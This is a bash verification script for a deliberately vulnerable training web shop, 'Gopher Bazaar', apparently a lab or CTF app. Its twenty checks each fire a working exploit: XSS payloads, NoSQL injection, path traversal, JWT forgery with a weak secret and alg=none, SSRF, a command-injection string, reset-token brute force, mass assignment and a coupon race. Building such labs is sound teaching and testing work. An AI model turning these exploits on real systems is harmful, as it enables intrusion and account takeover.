#!/usr/bin/env bash
# Verifies that every intentional vulnerability is still exploitable.
# Usage: scripts/verify.sh [BASE_URL] [INTERNAL_URL]
#   BASE_URL      where you reach the app (default http://127.0.0.1:8080)
#   INTERNAL_URL  how the app reaches itself, used for the SSRF check (default http://127.0.0.1:8080)
# Requires: bash, curl, jq, openssl, md5sum (or md5).
# Run against a fresh database (RESET_DB=true) for reliable results.
set -uo pipefail

BASE="${1:-http://127.0.0.1:8080}"
INTERNAL="${2:-http://127.0.0.1:8080}"
TMP="$(mktemp -d)"; trap 'rm -rf "$TMP"' EXIT
RUN="$RANDOM$RANDOM"
pass=0; fail=0

ok()  { echo "  ✅ $1"; pass=$((pass+1)); }
bad() { echo "  ❌ $1"; fail=$((fail+1)); }
check() { local id="$1" desc="$2"; shift 2; if "$@" >/dev/null 2>&1; then ok "$id $desc"; else bad "$id $desc"; fi; }
md5hex() { if command -v md5sum >/dev/null; then printf '%s' "$1" | md5sum | cut -d' ' -f1; else printf '%s' "$1" | md5 -q; fi; }
b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

# register <user> -> cookie jar $TMP/<user>
register() { curl -s -o /dev/null -c "$TMP/$1" -d "username=$1&email=$1@example.com&password=pw-$1" "$BASE/register"; }
cookie() { awk '$6=="session"{print $7}' "$TMP/$1"; }

echo "Gopher Bazaar vulnerability verification against $BASE"
curl -sf "$BASE/healthz" >/dev/null || { echo "app not reachable at $BASE"; exit 2; }

U="u$RUN"; register "$U"

check GB-01 "reflected XSS in search" \
  grep -q '<script>alert(1)</script>' <(curl -s "$BASE/search?q=%3Cscript%3Ealert(1)%3C/script%3E")

curl -s -o /dev/null -b "$TMP/$U" --data-urlencode "body=<img src=x onerror=alert('$RUN')>" -d rating=5 "$BASE/products/goroutine-mug/reviews"
check GB-02 "stored XSS in reviews" \
  grep -q "<img src=x onerror=alert('$RUN')>" <(curl -s "$BASE/products/goroutine-mug")

check GB-03 "username enumeration" bash -c "
  curl -s -d 'username=nobody$RUN&password=x' '$BASE/login' | grep -q 'No account found' &&
  curl -s -d 'username=admin&password=x' '$BASE/login' | grep -q 'Incorrect password'"

check GB-04 "IDOR on order #1001" \
  grep -q 'BAZAAR{0rd3r_1d0r' <(curl -s -b "$TMP/$U" "$BASE/orders/1001")

ADMIN_ID="$(curl -s "$BASE/api/products/gopher-plush/reviews" | jq -r '.[] | select(.username=="admin") | .user_id' | head -1)"
ADMIN_JSON="$(curl -s -b "$TMP/$U" "$BASE/api/users/$ADMIN_ID")"
check GB-05 "user API leaks private note" grep -q 'BAZAAR{1d0r' <<<"$ADMIN_JSON"

check GB-06 "unsalted MD5 hash (admin password = sunshine)" \
  test "$(jq -r .password_hash <<<"$ADMIN_JSON")" = "$(md5hex sunshine)"

check GB-07 "path traversal in invoice download" \
  grep -q 'BAZAAR{p4th' <(curl -s "$BASE/invoices/download?file=../secret/flag.txt")

check GB-08 "open redirect after logout" \
  grep -qi '^location: https://evil.example' <(curl -s -D - -o /dev/null "$BASE/logout?next=https://evil.example")

check GB-09 "NoSQL injection login bypass" \
  test "$(curl -s -H 'Content-Type: application/json' -d '{"username":"admin","password":{"$ne":""}}' "$BASE/api/login" | jq -r .user.role)" = admin

check GB-10 "filter override reveals hidden product" \
  grep -q 'BAZAAR{h1dd3n' <(curl -s -G --data-urlencode 'filter={"hidden":true}' "$BASE/api/products")

M="m$RUN"; register "$M"
curl -s -o /dev/null -b "$TMP/$M" -c "$TMP/$M" -H 'Content-Type: application/json' -d '{"role":"admin"}' "$BASE/api/profile"
check GB-11 "mass assignment to admin" \
  test "$(curl -s -o /dev/null -w '%{http_code}' -b "$TMP/$M" "$BASE/admin")" = 200

R="r$RUN"; register "$R"
curl -s -o /dev/null -b "$TMP/$R" -H 'Content-Type: application/json' -d '{"items":[{"slug":"channel-socks","quantity":-125000}]}' "$BASE/api/checkout"
check GB-12 "negative quantity buys the Golden Gopher" \
  grep -q 'BAZAAR{n3g4t1v3' <(curl -s -b "$TMP/$R" -H 'Content-Type: application/json' -d '{"items":[{"slug":"golden-gopher","quantity":1}]}' "$BASE/api/checkout")

HDR="$(printf '{"alg":"HS256","typ":"JWT"}' | b64url)"
PAY="$(printf '{"sub":"%s","username":"admin","role":"admin","exp":%d}' "$ADMIN_ID" $(( $(date +%s) + 3600 )) | b64url)"
SIG="$(printf '%s' "$HDR.$PAY" | openssl dgst -sha256 -hmac sunshine -binary | b64url)"
FORGED="$HDR.$PAY.$SIG"
check GB-13 "JWT forged with weak secret" \
  test "$(curl -s -o /dev/null -w '%{http_code}' -b "session=$FORGED" "$BASE/admin")" = 200

check GB-14 "SSRF reaches internal metadata" \
  grep -q 'BAZAAR{ssrf' <(curl -s -b "$TMP/$U" -H 'Content-Type: application/json' -d "{\"url\":\"$INTERNAL/internal/metadata\"}" "$BASE/api/image-preview")

check GB-15 "command injection in diagnostics" \
  grep -q 'PWNED_42' <(curl -s -b "session=$FORGED" --data-urlencode 'host=127.0.0.1; echo PWNED_$((6*7))' "$BASE/admin/diagnostics")

check GB-16 "debug endpoint leaks JWT secret" \
  test "$(curl -s "$BASE/debug/config" | jq -r .config.jwt_secret)" = sunshine

NONE="$(printf '{"alg":"none","typ":"JWT"}' | b64url).$(printf '{"sub":"x","username":"ghost","role":"admin"}' | b64url)."
check GB-17 "JWT alg=none accepted" \
  test "$(curl -s -o /dev/null -w '%{http_code}' -b "session=$NONE" "$BASE/admin")" = 200

V="v$RUN"; register "$V"
T0=$(date +%s); curl -s -o /dev/null -d "username=$V" "$BASE/forgot"; T1=$(date +%s)
for ts in $(seq $((T0-2)) $((T1+2))); do
  curl -s -d "token=$(md5hex "$V:$ts")&password=owned$RUN" "$BASE/reset" | grep -q 'Password updated' && break
done
check GB-18 "predictable reset token takeover" \
  grep -q 'Location: /' <(curl -s -D - -o /dev/null -d "username=$V&password=owned$RUN" "$BASE/login")

C="c$RUN"; register "$C"
for i in 1 2 3 4 5; do
  curl -s -o "$TMP/race$i" -w '%{http_code}\n' -b "$TMP/$C" -H 'Content-Type: application/json' \
    -d '{"items":[{"slug":"channel-socks","quantity":1}],"coupon":"GOPHER50"}' "$BASE/api/checkout" > "$TMP/race$i.code" &
done; wait
WINS=$(cat "$TMP"/race*.code | grep -c 201 || true)
check GB-19 "coupon race ($WINS parallel uses of a single-use coupon)" test "$WINS" -gt 1

check GB-20 "CORS reflects arbitrary origin with credentials" bash -c "
  curl -s -D - -o /dev/null -H 'Origin: https://evil.example' '$BASE/api/me' | grep -qi 'access-control-allow-origin: https://evil.example' &&
  curl -s -D - -o /dev/null -H 'Origin: https://evil.example' '$BASE/api/me' | grep -qi 'access-control-allow-credentials: true'"

echo
echo "Result: $pass passed, $fail failed"
[ "$fail" -eq 0 ]
